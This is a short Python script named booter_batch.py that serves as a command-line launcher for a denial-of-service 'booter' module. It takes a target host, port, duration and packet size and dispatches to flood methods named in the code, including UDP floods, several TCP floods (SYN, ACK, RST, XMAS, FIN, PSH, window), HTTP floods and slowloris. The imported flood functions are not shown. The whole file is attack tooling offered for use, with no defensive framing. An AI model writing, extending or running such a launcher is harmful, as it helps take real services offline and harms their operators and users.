#!/usr/bin/env python3
"""
booter_batch.py
Usage: python3 booter_batch.py <method_name> <target_or_ip> <port> <duration> <size>
"""
import os, sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import booter

def main():
    if len(sys.argv) < 6:
        print("usage: booter_batch.py <method> <target> <port> <duration> <size>")
        sys.exit(2)

    method   = sys.argv[1]
    target   = sys.argv[2]
    port     = int(sys.argv[3])
    duration = float(sys.argv[4])
    size     = int(sys.argv[5])

    fn = getattr(booter, method, None)
    if fn is None:
        print(f"[!] unknown booter method: {method}")
        sys.exit(3)

    print(f"[booter_batch] method={method} target={target}:{port} dur={duration}s size={size}")
    try:
        # UDP/TCP sigs: (ip, port, duration, packet_size)
        if method.startswith("udp_") or method.startswith("tcp_data"):
            fn(target, port, duration, size)
        elif method.startswith("tcp_syn") or method in ("tcp_ack_flood", "tcp_rst_flood",
                                                        "tcp_xmas_flood", "tcp_fin_flood",
                                                        "tcp_psh_flood", "tcp_window_flood"):
            fn(target, port, duration)
        elif method.startswith("http_") or method == "https_slowloris":
            fn(target, duration)  # URL form
    except KeyboardInterrupt:
        print("\n[booter_batch] interrupted")

if __name__ == "__main__":
    main()
